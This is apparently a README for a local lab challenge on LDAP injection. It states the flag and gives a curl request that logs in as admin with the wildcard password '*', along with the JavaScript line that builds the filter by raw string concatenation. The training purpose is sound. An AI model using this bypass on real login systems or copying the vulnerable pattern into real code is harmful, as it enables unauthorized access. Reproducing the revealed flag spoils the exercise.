# LDAP Injection — Easy

**Category:** 06-injection
**Flag:** `FLAG{ldap_injection_easy_ok}`

## Objective

Login builds an LDAP-style search filter directly from your input.
`*` is a wildcard in that syntax.

## Run

```bash
./run.sh   # port 14601
```

## Curl

```bash
curl -s -X POST http://localhost:14601/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"*"}'
```

## The Bug

```js
const filterStr = `(&(uid=${username})(userPassword=${password}))`;   // 🚨 raw concatenation
```

`(userPassword=*)` means "the userPassword attribute is present, any
value" — not "equals the literal character `*`." Supply it as the
password and the filter is satisfied without knowing the real one at
all. This is the single most common real-world LDAP injection pattern,
seen against exactly this `(&(uid=X)(password=Y))` template shape.
